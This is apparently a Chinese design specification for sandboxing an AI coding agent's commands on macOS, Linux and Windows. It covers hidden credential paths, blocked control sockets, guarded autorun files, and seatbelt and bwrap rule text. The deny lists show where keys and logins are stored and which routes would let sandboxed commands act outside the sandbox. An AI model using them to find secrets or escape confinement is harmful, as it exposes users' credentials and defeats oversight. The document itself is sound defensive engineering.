- E-218 **`place = "own"`：包自己一间。** 用这台机器上能用的隔离（先 `sandbox`，再 `container`）另造一个环境：根目录是 `pack-data/<包>/own/`（0700，`${DATA}` 也指它），包目录只读；看不到会话的项目，家目录照 E-217；网络照包的清单，会话是名单、断网时取交集。`own/` 和 `host/` 一样，会话里藏着（E-178 的办法）。所以会话里的命令改不了它的文件，也不在同一个隔离里，发不了信号给它。写了 `share = true` 的几个会话共用一个进程。两样隔离都没有：看名单下一个；没有下一个就用 `local` 起，`caps().note` 写 `pack p is not isolated on this machine`。理由：天气、翻译这种服务用不着你的项目，看不到就偷不走；和会话关在一间的，agent 一条 `pkill` 就把它停了。
- 浏览器的用户目录放会话临时目录或该身份自己的目录（归工具包）。端口在平衡档共用本机的，容器里分开。

**为什么**：临时目录名短，是因为 macOS 的本机 socket 路径最多 104 字节。**现有代码**：MCP 已经经 `env.exec` 启动（`crates/agent-std/src/ext/mcp/handshake.rs:310`），不用改。

**怎么测**：正常 `pack_mcp_confined`、`os_pack_image_container`、`programs_start_only_behind_one_door`；出错 `other_session_tmp_is_hidden`、`host_without_consent_skipped`、`host_pack_sees_empty_proxy_when_proxy_is_down`、`what_a_chat_can_change_is_found`、`changed_cache_never_starts_outside`；断电 `backend_gone_refuses_restore`；`own_place_sees_no_project`、`chat_cannot_touch_the_own_place`；不许误伤 `own_mcp_reads_home_login`、`place_falls_to_next`、`host_pack_gets_proxy_address`。

### 2.5 按工作区配不同规则 {#box-2-5}

**做完是什么样**：不同项目用不同的档、环境、网络、审批规则。

**怎么做**：用户的 `config.toml` 里写：

```toml
[workspace."~/work/client-a"]      # 这个目录和它下面的项目
preset = "careful"                  # 这几个键都能省
env = "container"
rw = ["~/work/shared-cache"]
hide = ["~/work/client-b"]
net = ["*.client-a.example"]
```

- E-23 只用路径最长的那一段，不叠加。它的位置在“任务写的”和“流程的 `[defaults]`”之间（`Level::Workspace`）。`rw`、`hide` 加在 `[env.sandbox]` 之上。审批规则跟着 `preset` 走，也可以写 `profile`。
- 不可信项目自己带的配置不读，照一期。

**为什么**：不用先信任陌生仓库，也能给它定更严的档。**现有代码**：一期只有 `[trust] projects`（`crates/agent-std/src/config/layers.rs:32`）。解析归 base（B-176），这边只收合并好的。

**怎么测**：正常 `workspace_longest_prefix`；出错 `untrusted_project_cannot_loosen`；断电不涉及；不许误伤 `no_workspace_table_same_as_before`。

## 3 能写哪、看不到哪 {#box-3}

### 3.1 默认能写的 {#box-3-1}

**做完是什么样**：常用工具不用任何配置就能写自己的缓存。

**怎么做**

- E-11 清单是代码里的一张表 `RW: &[(路径, 系统, 程序)]`。`$变量` 没设就用后面的默认值。

| 工具 | 默认能写 | 依据 |
|---|---|---|
| 通用（pip、uv、Playwright、ccache、go-build、deno、yarn 都在里面） | `$XDG_CACHE_HOME` 或 `~/.cache`；macOS 再加 `~/Library/Caches` | https://specifications.freedesktop.org/basedir-spec/latest/ 、https://pip.pypa.io/en/stable/topics/caching/ 、https://docs.astral.sh/uv/reference/storage/ 、https://playwright.dev/docs/browsers |
| cargo | `$CARGO_HOME` 或 `~/.cargo` 下的 `registry/`、`git/`、`.package-cache`、`.package-cache-mutate`、`.global-cache`；`$CARGO_TARGET_DIR` | https://doc.rust-lang.org/cargo/guide/cargo-home.html ；文件名见 cargo 0.90.0 的 `util/cache_lock.rs`、`core/global_cache_tracker.rs` |
| rustup | `$RUSTUP_HOME` 或 `~/.rustup` 下的 `toolchains/` `downloads/` `tmp/` `update-hashes/` | https://rust-lang.github.io/rustup/environment-variables.html ；子目录名没查到文档，T2 核对 |
| npm、bun | `~/.npm`、`~/.bun/install/cache` | https://docs.npmjs.com/cli/v11/using-npm/config 、https://github.com/oven-sh/bun/blob/main/docs/pm/global-cache.mdx |
| pnpm | macOS `~/Library/pnpm/store`，Linux `~/.local/share/pnpm/store` | https://pnpm.io/settings/store |
| uv 装的 Python | `~/.local/share/uv/python` | uv 那一页 |
| go | `$GOMODCACHE` 或 `~/go/pkg/mod`、`~/go/pkg/sumdb` | https://go.dev/ref/mod |
| gradle、maven、nuget | `~/.gradle` 下的 `caches/` `daemon/` `jdks/` `wrapper/`；`~/.m2/repository`；`~/.nuget/packages` | https://docs.gradle.org/current/userguide/directory_layout.html 、https://maven.apache.org/guides/mini/guide-configuring-maven.html 、https://learn.microsoft.com/nuget/consume-packages/managing-the-global-packages-and-cache-folders |

- E-12 临时目录能写：`/tmp`（macOS 上是 `/private/tmp`），macOS 再加 `/var/folders/…/T` 和 `…/C`；Windows 没有 `/tmp`，是你自己账户的那个（`%TEMP%`，`std::env::temp_dir()`）。例外见 E-15。
- E-13 你启动 openagent 时已经激活的 Python 环境能写：`VIRTUAL_ENV`、`CONDA_PREFIX` 指的目录。
- E-24 从根目录往上找第一个 `.git`，找到家目录为止（不含家目录）。是目录、又在根目录外面（会话开在仓库的子目录里），就给它加一条 `Write`。是文件（git 工作树、子模块），就按 `gitdir:` 找到真目录和它的 `commondir`；真目录里的 `gitdir` 文件或 `core.worktree` 指回这里，才加 `Write`。不然这两种会话里提交不了。
- 目录不存在时，只有那个程序在 `PATH` 上才替你建空目录（Linux 挂载要求目录先在），否则跳过。
- E-179 不放的，写成默认的 `Read` 规则，根目录、`rw` 开在家目录也改不了（路径长的说了算）：
  - 你平时直接敲的程序：`~/.cargo/bin`、`~/.local/bin`、`~/go/bin`、`/usr/local`、`/opt/homebrew`、npm 全局目录，和各个包的 `pack-data/<包>/bin/`（`base.md` B-242）。
  - 会自己生效、自己跑的：`~/.gradle/init.d`、`~/.cargo/config.toml`、`~/.gitconfig`、`~/.config/git`；shell 启动文件 `~/.zshenv` `~/.zprofile` `~/.zshrc` `~/.zlogin` `~/.bashrc` `~/.bash_profile` `~/.bash_login` `~/.profile` `~/.config/fish`；`~/Library/LaunchAgents`、`~/.config/systemd`、`~/.config/autostart`。Windows 另有：开机自启的 `~/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup`；`~/Documents/PowerShell`、`~/Documents/WindowsPowerShell`，启动脚本和敲命令时自动装进来的模块都在里面，整个文件夹都算；设了 `%OneDrive%` 的，它下面那份 `Documents` 里同样两个也算。位置见 https://learn.microsoft.com/en-us/windows/win32/shell/knownfolderid 、https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_profiles 。
  - 要改：把那一个写进 `rw`，或点头一次。会话就开在里面的（例如 `/usr/local/src/x`）照常能写。
  - Linux 上还不存在的文件拦不住新建：放一个空的占位会弄坏你的登录（空的 `~/.bash_profile` 会盖过 `~/.profile`）。由 E-18 那一行说出来。

**为什么**：判断标准只有一句：删了以后工具会自己重新下载的，放开。剩下的风险是命令改坏缓存里的包：用到它的下一条命令也在隔离里，隔离外起的程序不用这份缓存（E-201），所以接受它，不然每次装依赖都要问。E-179：改了这些，你下次开终端就在隔离外替它跑了。

**套用还是自己写**：没找到现成的总清单，自己写。

**怎么测**：正常 `rw_expands_env_and_home`；出错 `rw_missing_dir_skipped_without_program`、`autorun_files_stay_read_only_anywhere`、`new_login_file_on_linux_is_noted`；断电不涉及；不许误伤 `cargo_build_with_empty_registry`、`commit_from_subdir_and_worktree`。

### 3.2 默认看不到的 {#box-3-2}

**做完是什么样**：私钥、云账号、浏览器登录、我们自己的令牌读不到；别的照常读。

**怎么做**

- E-14 默认清单，不存在的跳过。每次起命令前重新看一遍，也重读 `grants.toml` 的 `withdrawn`（你收回的材料，`act.md` 6.4；没变就用内存里的），里面的路径当写明的 `hide`，`conn:`、`url:` 开头的跳过（归连接和网页工具）。这一段读不懂就用内存里上一份；刚启动的用 `grants.toml.last`（`act.md` P-36，上次读得懂的那份），一个错字不该让什么都干不了；连它也没有，读文件和命令才都报 `cannot read "withdrawn" in grants.toml: <原因>; fix it first`，因为那是你说过谁都不许再读的：

| 类 | 路径 | 留着能看的 |
|---|---|---|
| ssh | `~/.ssh` | `config`、`known_hosts`、`allowed_signers`、`*.pub` |
| 云和基础设施 | `~/.aws`、`~/.config/gcloud`、`~/.azure`、`~/.okta`、`~/.vault-token`、`~/.terraform.d/credentials.tfrc.json`、`~/.terraformrc` | — |
| 加密 | `~/.gnupg` | — |
| 别的 agent 的登录，和里面多半写着明文钥匙的配置 | `~/.claude/.credentials.json`、`~/.claude.json`、`~/.claude/mcp.json`、`~/.codex/auth.json`、`~/.codex/config.toml`、`~/.cursor/mcp.json`；`claude_desktop_config.json`（macOS 在 `~/Library/Application Support/Claude/`，Linux 在 `~/.config/Claude/`） | — |
| 只有发布才用的 | `~/.pypirc` | — |
| 浏览器的登录状态 | macOS：`~/Library/Application Support/` 下的 `Google/Chrome` `Chromium` `Microsoft Edge` `BraveSoftware` `Firefox`，`~/Library/Cookies`、`~/Library/Safari`；Linux：`~/.config/` 下的 `google-chrome` `chromium` `microsoft-edge` `BraveSoftware`，`~/.mozilla` | — |
| 我们自己的 | `~/.open-agent` | `config.toml`、`models.toml`、`profiles/`、`prompts/`、`skills/`、`agents/`、`commands/`、`flows/`、`packs/`；这个任务自己的 `work/<任务>/`；这个会话启用的包的 `pack-data/<包>/`（`plan` 放进 `rw`，能写；里面的 `host/`、`own/` 除外） |

- E-178 `pack-data/<包>/host/` 藏起来：浏览器程序的路径、浏览器的登录放这里，只有 `place = host` 的进程和主程序用；`own/` 一样藏着，只给 `place = own` 的（E-218）。造环境以前先替启用的包建好（0700），不然命令能抢先建一个。理由：隔离里改得了“隔离外起哪个程序”，就等于能在外面跑程序。
- E-171 带哪份由 `want.hide_set` 说：放手档 `None`，默认的不带；平衡档 `Normal`，上面这张表；谨慎档 `Strict`，再加 `~/.config/gh`、`~/.npmrc`、`~/.netrc`、`~/.git-credentials`、`~/.docker/config.json`、`~/.kube`、`~/.cargo/credentials.toml`、`~/Library/Keychains`、`~/.local/share/keyrings`、`~/.password-store`。平衡、谨慎档落到 `local` 时照样带，管住读写工具。
- E-164 `Env::hide(paths)`（会话中途收回材料、读到只许本机看的东西时）：只加不减，当写明的 `hide`，盖过 `rw`，从下一条命令起生效，正在跑的不动。`sandbox` 直接换一份 `View`；`container` 里挂着它的，换一个新容器：目录都还在，后台进程没了，照 E-45 说一句；`local` 只管读写工具，命令还读得到，`caps().note` 会说。以前起的后台进程照 E-67。
- E-217 **包的进程看得到哪些文件**（`narrow.files` 有值时）：在会话的 `View` 上加规则，照旧是路径长的说了算（E-6）。
  - 家目录第一层，文件和文件夹各加一条 `Hide`，每次起都重列。放回来的：会话的根目录；`see` 当 `Read`；`write` 当 `Write`（会话也写得到才加）；这一条命令的 `ExecSpec.rw`，那是你刚点过头的（`act.md` P-147）；E-11、E-13 的清单；`PATH` 里在家目录下的每一项和它的上一级（上一级是家目录、`~/.local` 的只放它自己）；程序自己的家，一张表 `TOOL_HOMES`：`~/.local/lib` `~/.local/share/{uv,pnpm,fnm,mise}` `~/.nvm` `~/.fnm` `~/.volta` `~/.asdf` `~/.pyenv` `~/.rbenv` `~/.sdkman` `~/.rustup` `~/.cargo` `~/.bun` `~/.deno` `~/go` `~/.nix-profile` `~/miniconda3` `~/anaconda3` `~/miniforge3` `~/.gitconfig` `~/.config/git`，macOS 再加 `~/Library/Python` `~/Library/Caches`。加一行就多认一家。
  - 藏的那份一律照谨慎档的（E-171），放手档的会话也是；`rw` 里别的目录不给。根目录就是家目录、`see` 里有 `~` 的，不加第一层那些 `Hide`，别的照旧。
  - 家目录以外（`/etc`、`/usr`、别的盘）照会话的：程序自己要用，也说不准哪些是你的。
  - 理由：照一张写死的名单藏，名单以外的别的项目照样漏出去；反过来只放写明的，`tax.pdf` 就不会跟着一个查天气的包走。`gh` 这种读自己登录的，包写 `read = ["~/.config/gh"]`。
- E-15 `/tmp` 里这些前缀也看不到、连不上：`openagent-`（自己的除外）、`tmux-`、`ssh-`、`vscode-`、`emacs`、`.X11-unix`、`.ICE-unix`、`com.apple.launchd.`（自己的 ssh-agent 除外）。它们是别的程序的控制口，往里写一句就等于在外面执行。
- 本机 socket 不许连：`/var/run/docker.sock`、`~/.docker/run/`、`~/.docker/desktop/`、`~/.colima/`、`~/.orbstack/run/`、`~/.rd/`、podman 的机器 socket、`/var/snap/lxd/`、`/var/lib/incus/`。Linux 的 `/run` 见 E-32。
- E-165 你在自己的配置里（`[env.sandbox] rw` 或 `[workspace]` 的 `rw`）明写了其中哪一个，就放那一个：`sandbox` 能连、能写，`container` 挂进去并加上它的组（`--group-add`）。会话开头提醒一行 `This gives commands full control of this machine through docker.`（docker 换成那个程序的名字）：`env::socket_notes(&BoxConfig) -> Vec<String>` 给出这几行（写在 `view.rs`），`plan` 放进 `SessionPlan.notes`，照 `base.md` B-61 打印。流程、包里写的不算。
- E-16 ssh-agent：`SSH_AUTH_SOCK` 指的里面有钥匙就用它，没有、连不上就用 E-176 那个（发一个“列钥匙”的请求，1 秒不答算没有）；两个都没有钥匙，用连得上的。平衡档传进这个变量，允许连这一个 socket；谨慎档不传。`caps().ssh_agent` 真 = 传了，里面有钥匙。
- E-176 Gateway 启动时和每 10 分钟调一次 `env::ssh_agent`（只在 Unix）；对话、`-p` 自己也调：`sandbox` 第一次起命令以前调一次，以后每条命令前只看那个 socket 还连不连得上，断了再调（起它的那个进程退了，看门进程会收掉它）：`SSH_AUTH_SOCK` 那个里没有钥匙，`[env] ssh_agent` 又不是 `false`，就在隔离外起 `ssh-agent -D -a <数据目录>/run/ssh.sock`（目录 0700；死的 socket 先删；登记进看门进程），再跑 `ssh-add <路径…>`：照会话的家目录（`HostDirs`）在 `.ssh/` 下找默认的五个名字 `id_rsa` `id_ecdsa` `id_ecdsa_sk` `id_ed25519` `id_ed25519_sk`，有哪个就写哪个的全路径（不带参数的 `ssh-add` 只认系统账户的家目录，不认 `HOME`，换过家目录的人加不进去）；macOS 上接着跑一次 `/usr/bin/ssh-add --apple-load-keychain`，口令存在钥匙串里的也加上。它没有终端，设 `SSH_ASKPASS_REQUIRE=never`，要口令的加不上，列进 `SshAgent.locked`，`doctor` 写 `run: SSH_AUTH_SOCK=<socket> ssh-add <私钥>`。一把默认私钥都没有就不起。你自己的 agent 不往里加东西。理由：开机起来的服务没有 agent，macOS 自带的常是空的，私钥又藏着，`git push` 一定失败。
- E-17 `[env.sandbox]` 的 `rw`、`hide` 能写绝对路径、`~/…`、`$变量/…`（变量没设就跳过这一项）；相对路径、通配报错。`hide` 里 `"!~/.ssh"` 是从默认清单里拿掉；清单里没有就报 `env.sandbox.hide: "!~/x" is not in the built-in list`。
- E-172 加在输出后面的行：先是环境的（E-18、E-45、E-47、E-63），再是 `Command exited with code <n>`，E-91 永远是最后一行。输出太长要截的时候，截的是命令自己的输出，这几行都留着。
- E-186 **你点过“这个文件夹都行”的，命令也写得到。** `bash` 每次起命令前问 `act.folders(<会话>)`（`act.md` P-95），放进 `ExecSpec.rw`，隔离给每个各加一条 `Write`；收回了，下一条命令起就没有。命令还带着 `outside: true`，拆得出的工作区外路径（`act.md` P-13）又全在这几个文件夹里的（E-187 点名的程序除外），结果末尾加一行 `[sandbox] ~/Downloads is writable in here now; run the next command without "outside": true`（占 E-91 的 3 次）：不说，模型会一直带着，一直问。环境自己不看授权：它不知道这是谁的会话。藏起来的、开机开终端会自己跑的（E-179）照旧写不了：路径长的说了算。只给 `sandbox`；`container` 里没挂的照旧走 `outside`。理由：不这样，整理一个文件夹要跑到隔离外几十次，点头点到麻木，放开的反而是整个程序。
- E-18 每条命令跑完，比一下这些的文件名、大小、修改时间：`.git/config`、`.git/hooks/`（含 E-24 找到的那个）；根目录的 `.vscode/tasks.json`、`.envrc`、`.mcp.json`、`.claude/settings.json`；`~/.rustup/toolchains/*/bin`；E-179 里这条命令写得到的；你放开给命令写的文件夹（E-186）里，各个仓库的 `.git/config`、`.git/hooks/`（前后扫的时候看得到，`act.md` P-71）。变了就在输出末尾加一行 `[note] this command changed files that run outside the sandbox: <路径，最多 5 个>`。不拦。`write`、`edit` 写的正好是其中一个，结果也加这一行，`this command` 换成 `this edit`。

**为什么**

- 清单照 Claude Code 那份（网址见第 1 节），加了我们自己的目录和浏览器：平常命令用不到。`gh`、`npm`、`docker` 的凭证留着能看，不然私有仓库、私有包装不了。
- 放行 ssh-agent：钥匙本身出不来。代价是命令也能用它登录你的服务器；介意就写 `hide = ["$SSH_AUTH_SOCK"]`，和 `[env] ssh_agent = false`。
- 不拦 `.git/config`、钩子：`git push -u`、`husky install` 都要写。存档点存着，能撤。

**怎么测**：正常 `private_key_hidden_pub_visible`、`starts_an_agent_when_none_is_running`、`editor_and_toolchain_files_are_noted`；出错 `cannot_rename_hidden_parent`（把 `~/.config` 改名再读 gcloud，读不到）、`hard_link_to_hidden_file_is_refused`、`other_spellings_of_a_hidden_path_are_hidden`、`sandbox_cannot_change_the_browser_program`、`sandbox_cannot_read_browser_logins`、`hide_applies_next_command`、`withdrawn_path_hidden_without_restart`；断电 `reopen_keeps_withdrawn_hidden`；包的进程 `pack_sees_only_what_it_wrote_down`，不许误伤 `common_programs_start_with_home_hidden`；不许误伤 `ls_home_has_no_errors`、`a_working_agent_is_left_alone`、`git_remote_add_works_and_notes`、`free_preset_reads_everything`、`docker_sock_in_rw_works`。

### 3.3 隔离外的服务也看不到 {#box-3-3}

**做完是什么样**：你自己配的服务照旧在隔离外跑；agent 读不到的那几处，它替 agent 也读不到。

**怎么做**

```rust
// agent-std/src/env/veil.rs（对外是 env::veil）：只拼参数，不起进程
pub struct Veil { pub set: HideSet, pub hide: Vec<PathBuf> /* 会话另藏的，EnvWant.hide */, pub own: Vec<PathBuf> /* 它自己的目录 */, pub reads: Vec<PathBuf>, pub off: bool /* hide = false */, pub browser: bool /* 包清单写了要开浏览器 */ }
pub struct Shown { pub hidden: Vec<PathBuf> /* 真藏住的，按字节排好 */, pub bare: Option<Bare> /* 一处都没藏的，为什么 */ }
pub enum Bare { Free /* 放手档 */, Off, OwnSandbox /* E-230 */, Unable(String) /* 这台机器做不到 */ }
impl Veil {
    pub fn look(&self, cfg: &BoxConfig, host: &HostDirs, have: &[EnvReport], program: &str, args: &[String]) -> Result<Shown, EnvError>;
    pub fn wrap(self, cfg: BoxConfig, host: HostDirs, envs: Arc<EnvProbe>) -> Wrap;   // 交给 LocalEnv::with_wrap（P15-E03）
}
pub fn hint(shown: &Shown, at: &str /* [mcp.aws] in config.toml */, words: &[String], said: &str) -> Option<String>;   // connect.md C-208
```

- E-228 **罩一层：保留正常服务，藏起来的名单看不见。Windows 按 E-229 从受限身份按需放行。**
  - 给谁：连接池在隔离外起的（`connect.md` C-206）；包的 `place = "host"`（E-166），清单 `[permissions] read` 写的当 `reads`。`local` 这个环境自己什么都不藏。`[[program]]` 不罩，它的参数逐个看过（`act.md` P-142）；钩子、取密钥的命令、你点过头的 `outside: true` 也不罩，跑什么是你写的、你点的。
  - 藏哪些：E-14 那份（哪一份由 `set` 定，E-171）、你写的 `hide`、会话另藏的、你收回的，每次起都现列。临时目录那几条（E-15、E-21）不在内：会话常把 `$TMPDIR` 里刚做好的图交给服务。
  - 放回：`own`；“留着能看的”那几样；`~/.open-agent/` 里会话自己看得到的那几份（照它的 `View`：自己那个任务的 `work/<任务>/`、启用的包的 `pack-data/<包>/`，其中 `host/`、`own/` 照藏；还没有的先建空的，不然 Linux 上后来建的看不见）。附件、副本都在里面。写了 `share = true`、几个会话共用一个的，放回整个 `work/`（`work/conn/` 里别的连接的照藏），那一行后面接 `; it can see files of every task`（`connect.md` C-208）。理由：闸门只看得见参数里的路径；一个自己把家目录找一遍的工具不带路径，会把另一个任务的合同、另一场对话的原话交过来。`~/.open-agent/` 里别的放回的只能读。
  - `reads`：藏的就是它、或在它下面的，去掉；它在藏的下面的，单放回它。收回的和 `~/.open-agent/` 里的，`reads` 放不开。
  - **程序自己的登录不藏**，看起的程序叫什么，一张表 `LOGINS`：`aws` `~/.aws`；`gcloud` `gsutil` `bq` `~/.config/gcloud`；`az` `~/.azure`；`terraform` `~/.terraform.d`、`~/.terraformrc`；`vault` `~/.vault-token`；`claude` 它在 E-14 里的那三个文件；`codex` `~/.codex/auth.json`、`~/.codex/config.toml`。谨慎档多藏的几样：`gh` `~/.config/gh`、`~/Library/Keychains`；`docker` `~/.docker/config.json`；`kubectl` `helm` `~/.kube`；`npm npx pnpm yarn bunx` `~/.npmrc`；`git` `~/.git-credentials`、`~/.netrc`。加一行就多认一家。
  - 私钥看不到了，`ssh` 还要登得上：另给 `SSH_AUTH_SOCK`，指哪个、哪一档不给，照 E-16、E-176。
  - 断电：没有自己的状态，每次起现算。
  - 理由：关进会话的隔离，很多服务起不来，所以不关，只挡那几处。**防的是好服务被 agent 指使去读，不是防坏服务**：未加限制时你装进来的程序以你的身份跑，它真想读，能叫别的程序替它读。代价：macOS 上起一次多约 11 毫秒（26.3 上量的，十次平均），起来以后没有；Linux 多一个 `bwrap` 父进程，多久没量。2026-12-23 在一台 Mac 上拿这样的规则跑过 node、npm、python3、uv、git、go、bun、osascript，都照常；前七样在工作目录的上一级藏着时也照常。
- E-229 **怎么拼。**

```
/usr/bin/sandbox-exec -D H0=<路径> … -p <规则> -- <程序> <参数…>
  规则：(version 1) (allow default)，然后每处一行，短路径在前
    藏    (deny file-read* file-write* (subpath (param "Hn"))) (allow file-read-metadata (literal (param "Hn")))
    放回  (allow file-read* file-write* (subpath (param "Hn")))；只能读的接一句 (deny file-write* (subpath (param "Hn")))
    最后  藏的每一处和它到家目录之间的每一级：(deny file-write-unlink (literal (param "Hn")))
bwrap --die-with-parent --dev-bind / / <每处一样，短路径在前> --chdir <目录> -- <程序> <参数…>
    藏    文件夹 --tmpfs P，文件 --ro-bind /dev/null P
    放回  --bind F F，只能读的 --ro-bind F F；最后给每个 --tmpfs P 补一条 --remount-ro P
```

  - 路径、不存在的跳过，照 E-25、E-31；已经在另一处放回的下面，不再写一遍；`bwrap` 照 E-34 找。非 Windows 能不能用，看 E-110 探 `sandbox` 的结果（起连接以前探，60 秒内探过的不重探）。
  - Windows 在 E-228 需罩的宿主路径，用受限身份。`look` 预检，`wrap` 经 E03 的 `Launch` 把启动交给固定、会话不可写的受信启动器。实际程序、实参及管道分开传，不拼 shell。现有 `Launch` 不增加字段，只用其原有程序、参数、目录和环境，通信走既有标准管道。启动器须已在受信系统可用并验证来源，参数只放非秘密策略引用。不能把来自项目的指令当作策略。保留程序登记、超时、整组回收、无窗口及原来的 `Wrap` 签名。`LocalEnv` 普通命令不改。不借此宣称有会话隔离、断网或可执行项目里的脚本。
  - 先在 Windows 做 E38 可行性试验。用经审查的安全封装或受信系统启动器建立独立受限主令牌（限制 SID、去特权、独立桌面），按对象 ACL 同时约束用户与限制 SID。禁用只限写的令牌。保留 `unsafe` 禁令、依赖和平台审查，E38 只组装参数，不在 veil.rs 调系统 API。若没有可用启动器或须另改平台层、依赖，停在试验，按原审批流程处理，未通过不得引入依赖。给必要运行文件读执行、专属缓存临时区，限已核程序自己的登录文件和本次授权项目所需读写。`reads`、`own`、View 放回与撤回仍按 E-228，禁止向整个家目录、通用用户组授权。不得静默改用户权限。旧配置按已核程序及原配置解析其专用登录，#326 固定测试安装的 files-mcp 只给 `~/.files-mcp-test/session`，项目按已给目录，原路径可用，不能靠改 HOME。别名、重解析点和硬链接按最终对象与身份核准，拒把敏感对象放回。
  - 起前关掉继承，单列必要通信句柄，禁止继承宿主文件、进程或令牌句柄。子进程继承同等限制且不能逃出回收组。把限制、登录和项目对象身份加入池键，授权变动不得复用。启动器从受信端接收策略，先在同限制下验证可用性与拒读，禁止先起后降权。缺能力或身份、对象、句柄边界无法保证时 `Unable` 拒启，C-208 明示，不回落同用户裸跑。正组未起或读不到登录仍失败。
  - 以下非 Windows 情形做不到的照旧起，不罩，`Bare::Unable` 带着原因，`connect list` 写出来（`connect.md` C-208）：Linux 没装 `bwrap`；Linux 上那个程序是 `snap` 装的（解开链接是 `/usr/bin/snap`，或在 `/snap/` 下面：`bwrap` 一律不许里面的程序提权，`snap` 起程序正要提一下，罩着就起不来，原因写 `it was installed with snap, which cannot start inside another layer`）；openagent 自己就在别的隔离里（E-29）。
  - 看门登记、整组停不变：`sandbox-exec` 把自己换成那个程序；`bwrap` 是组长，它一死里面的跟着死。`logs/outside.jsonl` 记真的那个程序，不记这一层（E-200）。
  - Linux 上罩着的服务调不了 `sudo`；要用的写 `hide = false`。
  - **Linux 上盖住的单个文件，被人改名换掉，那一层就没了**：“the mount point is removed in the mount namespace where it was a mount point”（https://man7.org/linux/man-pages/man7/mount_namespaces.7.html ）。Claude Code 每次刷新登录都这样换 `~/.claude.json`。`veil::again(pid, files) -> Result<(), String>`：起帮手 `__box-cover <进程号> <文件…>`（`env/os_inside.rs`，P15-E21）进到那个隔离里（`setns` 它的用户、挂载空间，进程号照 E-84 从 `/proc` 找），再盖一次 `/dev/null`，没盖上退出 1。谁叫它、盖不上怎么办，见 `connect.md` C-206。文件夹不会这样，macOS 认路径、也不会。
- E-230 **自己还要开一层隔离的，macOS 上罩不了。** 系统不许隔离里再套一层，外面那层什么都放开也不行：2026-12-23 在 macOS 26.3 上罩着起 Chrome，它报 `Failed to initialize sandbox` 就退了；加 `--no-sandbox` 才起得来，那是关掉浏览器自己的隔离，我们不替你加。所以认得的不罩：命令的词去掉版本号，有一个在表 `NESTS` 里：`@playwright/mcp` `chrome-devtools-mcp` `@modelcontextprotocol/server-puppeteer` `puppeteer-mcp-server` `xcodebuildmcp` `codex`。Linux 上里面还开得了一层的（E-110 试过）照罩，开不了的不罩。包清单写了 `[needs] browser = true` 的，哪个系统都不罩：它碰的文件另有 E-202 管着。
  - 不在表上的照罩，起不来时说得出来（`connect.md` C-208）。理由：拿不准就悄悄不罩，等于没有。

**为什么**：Claude Code、Codex、Cursor 的本机 MCP 都在沙箱外，什么都读得到（“Command hooks and local MCP servers run outside the sandbox, with the same access you have.”，https://code.claude.com/docs/en/sandboxing ）。全关、全不关都不好用，所以只挡“agent 自己也读不到的”。

**现有代码**：没有，插在 P15-E03 留的那一步上。**套用还是自己写**：自己写，约 240 行；程序是系统自带的和 `bwrap`。没用 sandbox-runtime 的宽松模式：它要连网络一起限（https://github.com/anthropics/sandbox-runtime/blob/main/README.md ）。

**怎么测**：正常 `veil_mac_text_is_exact`；出错 `a_server_outside_cannot_see_your_keys`；断电 `veiled_server_leaves_nothing_after_a_kill`；不许误伤 `everything_else_is_as_before`。别的在 P15-E38。

## 4 macOS 的隔离 {#box-4}

**做完是什么样**：命令在 `/usr/bin/sandbox-exec` 里跑，内核按规则文件拦。

**怎么做**：`env/seatbelt.rs` 只拼文字和参数，三个系统上都能测。

- E-25 命令变成：`/usr/bin/sandbox-exec -D R0=<路径> … -p <规则文字> -- <原程序> <原参数…>`。程序路径写死。目录一律用 `-D` 传，规则里只写 `(param "R0")`，路径里有引号也改不了规则的意思。
- E-26 规则文字按这个顺序，后面的压过前面的：

```scheme
(version 1)
(allow default)
; ① 能让别的程序替自己干活的口子，全关
(deny appleevent-send job-creation lsopen file-mount mach-priv-task-port mach-task-name
      signal process-info-setcontrol mach-lookup user-preference-write)
(allow signal (target same-sandbox))
(allow signal (signal-number 0))
(allow mach-priv-task-port (target same-sandbox))
(allow process-exec* (literal "/bin/ps") (with no-sandbox))
(allow mach-lookup (global-name "com.apple.system.opendirectoryd.libinfo") …)   ; 名单见 E-27
(deny file-ioctl (regex #"^/dev/bpf"))
; ② 写：先全关
(deny file-write*)
(allow file-write* (literal "/dev/null") (literal "/dev/zero") (literal "/dev/tty") (literal "/dev/ptmx")
                   (regex #"^/dev/ttys[0-9]+$") (literal "/dev/dtracehelper") (subpath "/dev/fd"))
; ③ 每条 PathRule 一行，短路径在前：
;    Write → (allow file-read* file-write* (subpath (param "Rn")))
;    Read  → (deny file-write* (subpath …)) (allow file-read* (subpath …))
;    Hide  → (deny file-read* file-write* (subpath …)) (allow file-read-metadata (literal …))
;            (deny network-outbound (remote unix-socket (subpath …)))
; ④ 不许改名：每个 Hide、根目录内的 Read，和它到最近一个 Write 目录之间的每一级
;    (deny file-write-unlink (literal (param "Rn")))
; ⑤ 本机 socket 名单和 /tmp 前缀（E-15），最后放回自己的 ssh-agent
; ⑥ 网络，见 E-28
(if (defined? 'TIOCSTI) (deny file-ioctl (ioctl-command TIOCSTI)))
```

- E-27 `mach-lookup` 用名单：取 Anthropic sandbox-runtime 那份（`macos-sandbox-utils.ts` 1151–1166 行）加 Codex 网络那份（`seatbelt_network_policy.sbpl`，含 `com.apple.trustd.agent`、`com.apple.SecurityServer`、`com.apple.SystemConfiguration.configd`）。不放 `com.apple.coreservices.appleevents`、`com.apple.CoreServices.coreservicesd`。两份都是 Apache-2.0，来源和版本记进 `THIRD_PARTY.md`。藏了 `~/Library/Keychains` 的（谨慎档）再去掉 `com.apple.SecurityServer`、`com.apple.securityd.xpc`，钥匙串才真的读不到；查证书的 `trustd.agent` 留着。去掉以后 HTTPS 查不了证书，就只藏文件、不去这两个。
- E-28 网络：
  - 通：不加规则。
  - 名单、断：`(deny network-outbound)`、`(allow network-outbound (remote ip "localhost:*"))`，再把这些端口关掉：系统代理（`scutil --proxy` 里开着的）和 `HTTP(S)_PROXY`、`ALL_PROXY` 里写的本机端口、`gateway.json` 里我们自己的端口。名单模式另外放代理的端口。`network-bind`、`network-inbound` 不限。本机 socket 放开，除了第 ③、⑤ 步藏掉的和 `/private/var/run/mDNSResponder`（域名查询也能带数据出去）。
- E-29 起不来时：它打印 `sandbox-exec: sandbox_apply: Operation not permitted`，说明 openagent 已经在别的隔离里。报 `this process already runs inside a sandbox and macOS refuses a second one; set env = "local" to rely on the outer one`。

**为什么**

- 从“全放再关”起步，sandbox-runtime 也有这样一档（同一文件 1119–1122 行）。读和网络本来就放开，全关起步只会多出一堆怪错。`mach-lookup` 例外：从这里能叫起隔离外的程序。
